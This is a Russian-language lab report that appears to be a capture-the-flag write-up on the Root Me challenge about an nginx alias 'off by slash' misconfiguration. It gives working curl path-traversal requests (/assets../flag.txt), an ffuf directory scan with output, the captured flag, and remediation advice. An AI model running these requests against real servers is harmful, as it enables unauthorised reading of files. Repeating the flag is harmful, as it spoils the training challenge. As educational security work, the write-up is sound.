# Лабораторная работа № 1 со звёздочкой
## Аудит конфигурации nginx на независимом учебном стенде Root Me

Проверены три сценария раскрытия доступа или служебных данных на независимом русскоязычном учебном стенде платформы Root Me (задание «Nginx - Alias Misconfiguration», подзаголовок «Off By Slash»). Объект аудита — конфигурация nginx тестового веб-приложения по адресу `http://challenge01.root-me.org:59092/`, предоставленного платформой специально для учебного поиска уязвимостей. Все проверки выполнены легально в рамках задания, сторонние боевые системы не затрагивались.

## 1. Path traversal через неверную конфигурацию alias (Off By Slash)

В конфигурации nginx для маршрута `/assets` допущена ошибка: директива `location` не имеет завершающего слэша при использовании `alias`. Из-за этого возникает рассинхронизация путей, позволяющая с помощью конструкции `../` выйти за пределы разрешённого каталога статики и обратиться к файлам в родительской директории.

При прямом обращении к `/assets/` сервер возвращает листинг разрешённой директории. При запросе `/assets../` открывается содержимое родительского каталога, где среди прочего расположен файл `flag.txt`, не предназначенный для публичного доступа. Последующее обращение к `/assets../flag.txt` возвращает содержимое флага.

![Листинг родительского каталога через path traversal](docs/screenshots/2-traversal-listing.png)

```text
PS C:\Users\rrr\4ikago-balls-> curl.exe -i http://challenge01.root-me.org:59092/assets../
HTTP/1.1 200 OK
Server: nginx/1.27.2
Date: Tue, 22 Dec 2026 19:19:00 GMT
Content-Type: text/html
Transfer-Encoding: chunked
Connection: keep-alive

<html>
<head><title>Index of /assets../</title></head>
<body>
<h1>Index of /assets../</h1><hr><pre><a href="../">../</a>
<a href="assets/">assets/</a>                                           24-Oct-2024 12:25
<a href="static/">static/</a>                                           24-Oct-2024 12:25
<a href="flag.txt">flag.txt</a>                                         04-Sep-2024 12:20
</pre><hr></body>
</html>
```

![Чтение закрытого файла flag.txt](docs/screenshots/4-flag.png)

```text
PS C:\Users\rrr\4ikago-balls-> curl.exe -i http://challenge01.root-me.org:59092/assets../flag.txt
HTTP/1.1 200 OK
Server: nginx/1.27.2
Date: Tue, 22 Dec 2026 19:23:08 GMT
Content-Type: text/plain
Content-Length: 25
Last-Modified: Wed, 04 Sep 2024 12:20:56 GMT
Connection: keep-alive
ETag: "66d850a8-19"
Accept-Ranges: bytes

RM{4lias_M1sC0nf_HuRtS!}
```

Для устранения уязвимости необходимо согласовывать наличие завершающего слэша в `location` и `alias` (либо использовать директиву `root` вместо `alias` там, где это возможно), а также отключать листинг директорий.

## 2. Перебор скрытых страниц через ffuf

Для поиска неопубликованных в навигации маршрутов выполнен перебор директорий с помощью утилиты `ffuf` по локальному словарю из 10 базовых имён (`assets`, `static`, `admin`, `login`, `backup`, `api`, `images`, `robots.txt`, `flag.txt`, `index.html`). Ответы со статусом `404` исключены из вывода.

В результате перебора обнаружена директория `assets`, возвращающая `301 Moved Permanently`. Именно этот маршрут стал отправной точкой для эксплуатации ошибки конфигурации `alias`.

![Перебор директорий через ffuf](docs/screenshots/5-ffuf-scan.png)

```text
PS C:\Users\rrr\4ikago-balls-> ffuf -u http://challenge01.root-me.org:59092/FUZZ -w wordlist.txt -fc 404 -noninteractive

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : http://challenge01.root-me.org:59092/FUZZ
 :: Wordlist         : FUZZ: C:\Users\rrr\4ikago-balls-\wordlist.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 404
________________________________________________

assets                  [Status: 301, Size: 169, Words: 5, Lines: 8, Duration: 57ms]
:: Progress: [10/10] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 0 ::
```

Для защиты следует ограничивать доступ к служебным и статическим разделам на уровне конфигурации nginx и не полагаться на сокрытие имён каталогов.

## 3. Раскрытие версии nginx и включённый листинг каталогов

В ответах сервера заголовок `Server` возвращает точную версию ПО (`nginx/1.27.2`), а при запросе к `/assets/` включена выдача содержимого каталога (`Index of /assets/`). Это раскрывает сведения об инфраструктуре и облегчает подбор известных уязвимостей и поиск скрытых файлов.

![Раскрытие версии nginx и листинг /assets/](docs/screenshots/1-request-headers.png)

```text
PS C:\Users\rrr\4ikago-balls-> curl.exe -i http://challenge01.root-me.org:59092/assets/
HTTP/1.1 200 OK
Server: nginx/1.27.2
Date: Tue, 22 Dec 2026 19:16:54 GMT
Content-Type: text/html
Transfer-Encoding: chunked
Connection: keep-alive

<html>
<head><title>Index of /assets/</title></head>
<body>
<h1>Index of /assets/</h1><hr><pre><a href="../">../</a>
</pre><hr></body>
</html>
```

В публичном окружении рекомендуется скрывать точную версию с помощью директивы `server_tokens off;` и отключать автоматический листинг директорий (`autoindex off;`).

## Результат

Взлом учебного стенда признан успешным: в рамках легального задания Root Me подтверждены три сценария — обход каталога (path traversal / Off By Slash), перебор страниц через `ffuf` и раскрытие служебных данных/версии nginx. Получен доступ к файлу `flag.txt`, который не должен был быть доступен извне (`RM{4lias_M1sC0nf_HuRtS!}`). Скриншоты попыток и подтверждения доступа приложены. Реальные сторонние сайты не затрагивались, DDoS и подбор паролей не использовались.